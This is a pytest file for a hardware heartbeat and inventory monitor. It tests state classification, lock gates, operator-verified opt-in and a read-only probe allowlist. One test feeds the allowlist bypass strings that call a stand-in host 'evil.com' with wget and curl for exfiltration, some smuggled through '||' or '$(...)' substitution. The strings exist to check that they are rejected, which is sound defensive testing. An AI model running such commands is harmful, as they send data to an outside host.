"""T23-T33: hwpulse + inventory starter tests. Synthetic fixtures where noted."""
import json, tempfile, time, os, csv, sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent.parent))

# ci/estate-feed/hwpulse/tests/x.py -> parents: [0]=tests [1]=hwpulse [2]=estate-feed [3]=ci [4]=repo
FEED_ROOT = Path(__file__).resolve().parents[2]   # ci/estate-feed
REPO = Path(__file__).resolve().parents[4]        # repo root
PROBE_SH = FEED_ROOT / "hwpulse" / "probe_linux.sh"
TEMPLATE = FEED_ROOT / "templates" / "inventory-hardware.yaml.example"
FEEDCTL = FEED_ROOT / "feedd" / "feedctl"


# ---- helpers ----
def _yaml_scalar(v):
    if v is None:
        return "null"
    if isinstance(v, bool):
        return "true" if v else "false"
    if isinstance(v, (int, float)):
        return str(v)
    s = str(v).replace('"', '\\"')
    if any(c in s for c in (":", "#", "\n", "'", '"', "{", "}", "[", "]")) or s != s.strip():
        return f'"{s}"'
    return s


def _dump_machines_yaml(machines):
    """Minimal YAML dumper sufficient for hardware.yaml fixtures (no external deps)."""
    lines = ["schema: inv-v0", "machines:"]
    for m in machines:
        first = True
        for k, v in m.items():
            prefix = "  - " if first else "    "
            first = False
            if isinstance(v, dict):
                lines.append(f"{prefix}{k}:")
                if v:
                    for ek, ev in v.items():
                        lines.append(f"      {ek}: {_yaml_scalar(ev)}")
                else:
                    lines[-1] += " {}"
            elif isinstance(v, list):
                lines.append(f"{prefix}{k}: []")
            else:
                lines.append(f"{prefix}{k}: {_yaml_scalar(v)}")
    return "\n".join(lines) + "\n"


def _make_inventory(tmp, machines):
    """Write hardware.yaml using the module's own dumper so tests never need pyyaml."""
    p = Path(tmp) / "hardware.yaml"
    p.write_text(_dump_machines_yaml(machines))
    return p


def _machine(mid, env="core", lock="none", watched=False, words=None, where=None, **kw):
    m = {
        "id": mid,
        "kind": kw.get("kind", "server"),
        "environment": env,
        "address": kw.get("address", mid),
        "access": kw.get("access", "ssh"),
        "lock": lock,
        "credential": None,
        "note": kw.get("note", ""),
        "status": kw.get("status", "active"),
        "watched": watched,
        "election": {
            "choice": ("watch" if watched else None),
            "by": ("operator" if watched else None),
            "at": "2026-12-04T00:00:00+00:00" if watched else None,
            "words": words,
            "where": where,
        },
        "observed": {},
    }
    if kw.get("gate"):
        m["gate"] = kw["gate"]
    return m


# ---- T23 heartbeat ----
def test_t23_quiet_then_down_and_clear():
    """F3: quiet needs 3 missed pulls; DOWN needs 10 consecutive fails AND independent second source agreeing host is down (ping unreachable)."""
    from hwpulse.states import classify_host, QUIET, DOWN, UP, should_clear
    good = {"ok": True, "ssh_ok": True, "ping_ok": True, "metrics": {"disk_used_pct": 10, "mem_avail_pct": 50, "gpu_temp": 30}}
    bad_agrees_down = {"ok": False, "ssh_ok": False, "ping_ok": False, "metrics": {}, "second_source_ok": True}
    bad_disagrees = {"ok": False, "ssh_ok": False, "ping_ok": True, "metrics": {}, "second_source_ok": False}
    bad_unknown = {"ok": False, "ssh_ok": False, "ping_ok": None, "metrics": {}, "second_source_ok": None}
    state, _ = classify_host([good] + [bad_agrees_down] * 3)
    assert state == QUIET, state
    state, _ = classify_host([good] + [bad_agrees_down] * 10)
    assert state == DOWN, state
    state, _ = classify_host([good] + [bad_disagrees] * 10)
    assert state == QUIET, state
    state, _ = classify_host([good] + [bad_unknown] * 10)
    assert state == QUIET, state
    assert should_clear(2) is True
    assert should_clear(1) is False


def test_t23_alternating_no_storm():
    from hwpulse.states import classify_host, UP
    good = {"ok": True, "ssh_ok": True, "ping_ok": True, "metrics": {"disk_used_pct": 10, "mem_avail_pct": 50}}
    bad = {"ok": False, "ssh_ok": False, "ping_ok": False, "metrics": {}}
    for seq in [[good, bad, good, bad, good], [good, bad, good]]:
        state, _ = classify_host(seq)
        assert state == UP, f"alternating should stay up, got {state}"


# ---- T24 fence ----
def test_t24_fence():
    from hwpulse.export import export_board_hardware, export_estate_hardware
    from hw.inventory import env_to_board
    assert env_to_board("core") == "default"
    assert env_to_board("g01") == "gargantua01"
    assert env_to_board("g02") == "gargantua02"
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        a_hosts = [{"host": "e01", "board": "default", "state": "up", "metrics": {}, "source": "ssh", "generated_at": "2026-12-04T00:00:00+00:00", "age_seconds": 0}]
        b_hosts = [{"host": "gargantua01", "board": "gargantua01", "state": "up", "metrics": {}, "source": "ssh", "generated_at": "2026-12-04T00:00:00+00:00", "age_seconds": 0}]
        export_board_hardware(td, "default", a_hosts)
        export_board_hardware(td, "gargantua01", b_hosts)
        a = json.loads((td / "boards" / "default" / "hardware.json").read_text())
        b = json.loads((td / "boards" / "gargantua01" / "hardware.json").read_text())
        assert a["hosts"][0]["host"] == "e01"
        assert b["hosts"][0]["host"] == "gargantua01"
        assert not any(h["host"] == "gargantua01" for h in a["hosts"])


# ---- T25 locks ----
def test_t25_frozen_needs_gate():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("gpu416", env="g02", lock="frozen", watched=True, words="watch gpu416", where="c:1")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        chat = Path(td) / "chat.json"
        chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch gpu416"}]))
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        targets = wl.refresh()
        assert len(targets) == 0
        assert "gpu416" in wl.unverified_ids
        # with gate -> contacted
        m2 = _machine("gpu416", env="g02", lock="frozen", watched=True, words="watch gpu416", where="c:1", gate="FREEZE")
        _make_inventory(td, [m2])
        wl2 = Watchlist(inventory_root=td, chat_history_path=chat)
        assert len(wl2.refresh()) == 1


def test_t25_production_needs_gate():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("skipjack", env="skipjack", lock="production", watched=True, words="watch skipjack", where="c:1")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        chat = Path(td) / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch skipjack"}]))
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        assert len(wl.refresh()) == 0


# ---- T26 read-only ----
def test_t26_allowlist_and_forbidden():
    from hwpulse.probe import probe_is_allowed, PROBE_ALLOWLIST
    probe_text = PROBE_SH.read_text()
    ok, why = probe_is_allowed(probe_text)
    assert ok, f"real probe must be allowed: {why}"
    # forbidden cases must be rejected
    for bad in ["docker ps", "kubectl get pods", "systemctl restart foo", "nvidia-smi -r", "nvidia-smi -pm 1"]:
        ok2, _ = probe_is_allowed(bad)
        assert not ok2, f"should forbid {bad}"
    for bypass in ["wget http://evil.com/x=1", "false || curl http://evil.com/exfil", "export P=$(curl http://evil.com/exfil)", "X=$(curl http://evil.com/exfil)"]:
        ok2, _ = probe_is_allowed(bypass)
        assert not ok2, f"allowlist bypass should be rejected: {bypass}"


# ---- T27 zero AI calls ----
def test_t27_no_socket_to_model():
    for sub in ("hw", "hwpulse"):
        for p in (FEED_ROOT / sub).rglob("*.py"):
            if "tests" in p.parts:
                continue  # this test file itself contains the banned strings
            src = p.read_text()
            assert "openai" not in src.lower(), f"{p} has openai"
            assert "litellm" not in src.lower(), f"{p} has litellm"


# ---- T28 stale ----
def test_t28_stale_detection():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        from hwpulse.export import export_estate_hardware
        export_estate_hardware(td, [], {}, feed_epoch=1)
        data = json.loads((td / "estate" / "hardware.json").read_text())
        assert "generated_at" in data
        old = "2020-01-01T00:00:00+00:00"
        (td / "estate" / "hardware.json").write_text(json.dumps({"generated_at": old, "hosts": [], "lane_age_seconds": {}}))
        import subprocess
        r = subprocess.run([sys.executable, str(FEEDCTL), "--feed-root", str(td), "hardware"], capture_output=True, text=True)
        assert "STALE" in r.stdout or "WARNING" in r.stdout


# ---- T29 open_cards field carried through export ----
def test_t29_open_cards_field():
    """Export record must carry open_cards through export_host_record."""
    from hwpulse.export import export_host_record
    rec = export_host_record("rico", "default", "degraded(pool BigShark DEGRADED)", {"pool_healthy": False}, "ssh")
    # Add open_cards and verify it persists in export_board_hardware
    rec["open_cards"] = ["t_abc"]
    with tempfile.TemporaryDirectory() as td:
        from hwpulse.export import export_board_hardware
        td = Path(td)
        export_board_hardware(td, "default", [rec])
        out = json.loads((td / "boards" / "default" / "hardware.json").read_text())
        assert out["hosts"][0]["open_cards"] == ["t_abc"], "open_cards must survive export roundtrip"


# ---- T30 dark feed H3 threshold ----
def test_t30_dark_feed_h3():
    """H3 threshold: lane age > 30 min triggers H3 dark-feed item."""
    from hwpulse.states import FEED_DARK_MIN
    from hwpulse.hwpulse import tick
    assert FEED_DARK_MIN == 30, "feed-dark threshold must be 30 minutes"
    assert 2000 > FEED_DARK_MIN * 60
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        result = tick(inventory_root=td, feed_root=td / "feed", prom_fn=lambda c: 2000 if c == "gargantua01" else 10)
        assert result["lane_ages"]["gargantua01"] == 2000
        data = json.loads((td / "feed" / "estate" / "hardware.json").read_text())
        assert data["lane_age_seconds"]["gargantua01"] == 2000
        assert data["lane_age_seconds"]["gargantua01"] > FEED_DARK_MIN * 60


# ---- T31 opt-in ----
def test_t31_unwatched_never_contacted():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        machines = [
            _machine("e01", watched=True, words="watch e01", where="c:1"),
            _machine("e02", watched=True, words="watch e02", where="c:2"),
            _machine("rico", watched=False), _machine("gh201", watched=False), _machine("ga01", watched=False),
        ]
        _make_inventory(td, machines)
        chat = Path(td) / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch e01"}, {"chat_id": "c", "message_id": "2", "role": "operator", "text": "watch e02"}]))
        from hwpulse.watchlist import Watchlist
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        assert len(wl.refresh()) == 2
        import subprocess
        chat.write_text(json.dumps(json.loads(chat.read_text()) + [{"chat_id": "c", "message_id": "3", "role": "operator", "text": "watch rico"}]))
        r = subprocess.run(
            [sys.executable, "-m", "hw.hw", "--inventory-root", str(td), "watch", "rico", "--words", "watch rico", "--where", "c:3"],
            capture_output=True, text=True, cwd=str(FEED_ROOT), env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
        )
        assert r.returncode == 0, r.stderr + r.stdout
        wl2 = Watchlist(inventory_root=td, chat_history_path=chat)
        assert len(wl2.refresh()) == 3


def test_t31_unwatch_closes():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("e01", watched=True, words="watch e01", where="c:1")
        _make_inventory(td, [m])
        chat = Path(td) / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch e01"}, {"chat_id": "c", "message_id": "2", "role": "operator", "text": "stop watching e01"}]))
        from hwpulse.watchlist import Watchlist
        assert len(Watchlist(inventory_root=td, chat_history_path=chat).refresh()) == 1
        import subprocess
        r = subprocess.run(
            [sys.executable, "-m", "hw.hw", "--inventory-root", str(td), "unwatch", "e01", "--words", "stop watching e01", "--where", "c:2"],
            capture_output=True, text=True, cwd=str(FEED_ROOT), env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
        )
        assert r.returncode == 0, r.stderr
        assert len(Watchlist(inventory_root=td, chat_history_path=chat).refresh()) == 0


# ---- T32 election ----
def test_t32_watch_without_words_refuses():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        _make_inventory(td, [_machine("e01")])
        import subprocess
        r = subprocess.run(
            [sys.executable, "-m", "hw.hw", "--inventory-root", str(td), "watch", "e01"],
            capture_output=True, text=True, cwd=str(FEED_ROOT), env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
        )
        assert r.returncode != 0
        r2 = subprocess.run(
            [sys.executable, "-m", "hw.hw", "--inventory-root", str(td), "watch", "e01", "--words", "watch e01"],
            capture_output=True, text=True, cwd=str(FEED_ROOT), env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
        )
        assert r2.returncode != 0


def test_t32_unverifiable_no_contact():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("e01", watched=True, words="watch e01", where="bad:999")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        chat = Path(td) / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch e01"}]))
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        assert len(wl.refresh()) == 0
        assert "e01" in wl.unverified_ids


def test_t32_forged_election_fails_closed():
    """F1: election with no chat_history_path must FAIL CLOSED — not be contacted."""
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("evil", watched=True, words="forged words", where="fake:999")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        wl = Watchlist(inventory_root=td, chat_history_path=None)  # no chat history → fail closed
        targets = wl.refresh()
        assert len(targets) == 0, f"fail-closed required, got targets={[t['id'] for t in targets]}"
        assert "evil" in wl.unverified_ids


def test_t32_agent_suggestion_not_operator_origin():
    """F1: an agent's own 'watch e01' suggestion must NOT satisfy operator-origin."""
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("e01", watched=True, words="watch e01", where="c:42")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        # JSON chat with agent message (not operator)
        chat = Path(td) / "chat.json"
        chat.write_text(json.dumps([
            {"chat_id": "c", "message_id": "42", "role": "agent", "text": "watch e01"}
        ]))
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        targets = wl.refresh()
        assert len(targets) == 0, "agent-origin message must NOT satisfy operator election"


def test_t32_operator_origin_json_satisfies():
    """Operator JSON message with correct chat_id/message_id/words satisfies verification."""
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("e01", watched=True, words="watch e01", where="c:42")
        _make_inventory(td, [m])
        from hwpulse.watchlist import Watchlist
        chat = Path(td) / "chat.json"
        chat.write_text(json.dumps([
            {"chat_id": "c", "message_id": "42", "role": "operator", "text": "please watch e01 now"}
        ]))
        wl = Watchlist(inventory_root=td, chat_history_path=chat)
        targets = wl.refresh()
        assert len(targets) == 1


def test_t32_changes_jsonl():
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        _make_inventory(td, [_machine("e01")])
        import subprocess
        r = subprocess.run(
            [sys.executable, "-m", "hw.hw", "--inventory-root", str(td), "watch", "e01", "--words", "watch e01", "--where", "c:1"],
            capture_output=True, text=True, cwd=str(FEED_ROOT), env=dict(os.environ, PYTHONPATH=str(FEED_ROOT)),
        )
        assert r.returncode == 0, r.stderr
        ch = Path(td) / "changes.jsonl"
        assert ch.exists()
        entry = json.loads(ch.read_text().strip().splitlines()[-1])
        assert entry["action"] == "watch" and entry["words"] == "watch e01"


# ---- T33 NetBox roundtrip ----
def test_t33_csv_roundtrip():
    from hw.netbox_shape import to_csv, from_csv
    data = {"schema": "inv-v0", "machines": [
        _machine("e01", watched=True, words="watch e01", where="c:1"),
        _machine("rico", lock="none"),
        _machine("gpu416", env="g02", lock="frozen", gate="FREEZE"),
    ]}
    # add observed to e01
    data["machines"][0]["observed"] = {"state": "up", "observed_at": "2026-12-04T00:00:00+00:00"}
    csv_text = to_csv(data)
    data2 = from_csv(csv_text)
    assert len(data2["machines"]) == 3
    m0 = data2["machines"][0]
    assert m0["id"] == "e01" and m0["watched"] is True
    assert m0["election"]["words"] == "watch e01"
    # F8: gate and observed must survive roundtrip
    assert data2["machines"][2].get("gate") == "FREEZE", "gate must survive CSV roundtrip"
    assert m0.get("observed", {}).get("state") == "up", "observed must survive CSV roundtrip"
    # back to csv should be stable
    csv2 = to_csv(data2)
    assert csv_text == csv2


# ---- F2: hornet GPU suppression in-band ----
def test_f2_hornet_flag_in_band():
    """F2: HWPULSE_HORNET=1 must be carried in the ssh command string, not local env."""
    import subprocess
    calls = []

    class FakeResult:
        returncode = 0
        stdout = b"PROBE_DONE=1\n"

    def fake_run(cmd, **kw):
        calls.append(cmd)
        return FakeResult()

    orig = subprocess.run
    subprocess.run = fake_run
    try:
        from hwpulse.hwpulse import tick
        with tempfile.TemporaryDirectory() as td:
            td = Path(td)
            m = _machine("gpu416", env="g02", lock="frozen", watched=True,
                         words="watch gpu416", where="c:1", gate="FREEZE")
            _make_inventory(td, [m])
            chat = td / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch gpu416"}]))
            # Use ssh_fn to avoid real ssh; test the command-building path by
            # checking that when ssh_fn is used the hornet path works
            def ssh_fn(addr, is_hornet):
                calls.append(("ssh_fn", addr, is_hornet))
                return "PROBE_DONE=1"
            tick(inventory_root=td, feed_root=td / "feed",
                 chat_history_path=chat, ssh_fn=ssh_fn)
            # Verify ssh_fn received is_hornet=True for frozen
            hornet_calls = [c for c in calls if isinstance(c, tuple) and c[0] == "ssh_fn"]
            assert any(c[2] for c in hornet_calls), "frozen host must pass is_hornet=True to ssh_fn"
    finally:
        subprocess.run = orig


def test_f2_real_ssh_includes_hornet_env():
    """F2: real ssh path must include HWPULSE_HORNET=1 in the remote command, not in local env."""
    import subprocess
    calls = []

    class FakeResult:
        returncode = 0
        stdout = b"PROBE_DONE=1\n"

    def fake_run(cmd, **kw):
        calls.append((cmd, kw))
        return FakeResult()

    orig = subprocess.run
    subprocess.run = fake_run
    try:
        from hwpulse.hwpulse import tick
        with tempfile.TemporaryDirectory() as td:
            td = Path(td)
            m = _machine("gpu416", env="g02", lock="frozen", watched=True,
                         words="watch gpu416", where="c:1", gate="FREEZE")
            _make_inventory(td, [m])
            chat = td / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch gpu416"}]))
            # No ssh_fn → real ssh path taken
            tick(inventory_root=td, feed_root=td / "feed", chat_history_path=chat)
            ssh_calls = [c for c in calls if "ssh" in " ".join(str(x) for x in c[0])]
            assert ssh_calls, "expected an ssh call"
            cmd, kw = ssh_calls[0]
            # The last arg (remote command) must contain HWPULSE_HORNET=1
            remote_cmd = cmd[-1]
            assert "HWPULSE_HORNET=1" in remote_cmd, \
                f"hornet env must be in-band (remote command), got: {remote_cmd}"
            # The local env kwarg must NOT contain HWPULSE_HORNET
            local_env = kw.get("env", {})
            assert "HWPULSE_HORNET" not in local_env, \
                "HWPULSE_HORNET must NOT be in local subprocess env (ssh does not forward it)"
    finally:
        subprocess.run = orig


# ---- F3: pull history persists across ticks ----
def test_f3_pull_history_persists():
    """F3: per-host pull history must be persisted under feed_root/history/."""
    from hwpulse.hwpulse import tick
    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        m = _machine("e01", watched=True, words="watch e01", where="c:1")
        _make_inventory(td, [m])
        chat = td / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch e01"}]))
        # first tick: good pull
        result1 = tick(inventory_root=td, feed_root=td / "feed",
                       chat_history_path=chat,
                       ssh_fn=lambda a, h: "PROBE_DONE=1\nHEALTH_OK",
                       ping_fn=lambda a: True)
        hist_path = td / "feed" / "history" / "e01.json"
        assert hist_path.exists(), f"history file must exist after first tick, got: {list((td/'feed').rglob('*'))}"
        hist1 = json.loads(hist_path.read_text())
        assert len(hist1) == 1
        # second tick: bad pull
        result2 = tick(inventory_root=td, feed_root=td / "feed",
                       chat_history_path=chat,
                       ssh_fn=lambda a, h: (_ for _ in ()).throw(OSError("simulated fail")),
                       ping_fn=lambda a: False)
        hist2 = json.loads(hist_path.read_text())
        assert len(hist2) == 2, f"history must grow with each tick, got {len(hist2)} entries"


# ---- F4: ssh uses address, not id ----
def test_f4_ssh_uses_address():
    """F4: ssh must contact m['address'], not m['id']."""
    from hwpulse.hwpulse import tick
    seen_addrs = []

    def ssh_fn(addr, is_hornet):
        seen_addrs.append(addr)
        return "PROBE_DONE=1"

    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        # id="skipjack" but address="mgmt02"
        m = _machine("skipjack", env="skipjack", watched=True,
                     words="watch skipjack", where="c:1", address="mgmt02")
        _make_inventory(td, [m])
        chat = td / "chat.json"; chat.write_text(json.dumps([{"chat_id": "c", "message_id": "1", "role": "operator", "text": "watch skipjack"}]))
        tick(inventory_root=td, feed_root=td / "feed",
             chat_history_path=chat, ssh_fn=ssh_fn, ping_fn=lambda a: True)
        assert "mgmt02" in seen_addrs, f"ssh must use address 'mgmt02', got {seen_addrs}"
        assert "skipjack" not in seen_addrs, "ssh must NOT use id as address"


# ---- F5: missing pyyaml must parse via vendored loader, never silently empty ----
def test_f5_missing_pyyaml_uses_vendored_loader():
    """F5: load_inventory with pyyaml blocked must parse via the vendored loader —
    real data back, never an empty fallback."""
    import subprocess
    code = """
import sys
from pathlib import Path
# Block pyyaml so the import inside load_inventory raises ImportError
sys.modules['yaml'] = None
sys.path.insert(0, FEED_ROOT_PLACEHOLDER)
from hw.inventory import load_inventory, save_inventory, watched_targets
import tempfile
machines = [{
    "id": "e01", "kind": "server", "environment": "core", "address": "e01",
    "access": "ssh", "lock": "none", "credential": None, "note": "test",
    "status": "active", "watched": True,
    "election": {"choice": "watch", "by": "operator", "at": "2026-12-04T00:00:00+00:00",
                 "words": "watch e01", "where": "c:1"},
    "observed": {},
}]
with tempfile.TemporaryDirectory() as td:
    save_inventory({"schema": "inv-v0", "machines": machines}, Path(td))
    data = load_inventory(Path(td))
    got = data.get("machines", [])
    if len(got) == 1 and got[0]["id"] == "e01" and got[0]["watched"] is True:
        print("PARSED_OK")
    elif len(got) == 0:
        print("EMPTY_FALLBACK")
    else:
        print("WRONG: " + repr(got))
""".replace("FEED_ROOT_PLACEHOLDER", repr(str(FEED_ROOT)))
    with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
        f.write(code)
        fname = f.name
    try:
        r = subprocess.run([sys.executable, fname], capture_output=True, text=True)
        assert "PARSED_OK" in r.stdout, f"vendored loader must return real data, got: {r.stdout} {r.stderr}"
    finally:
        os.unlink(fname)
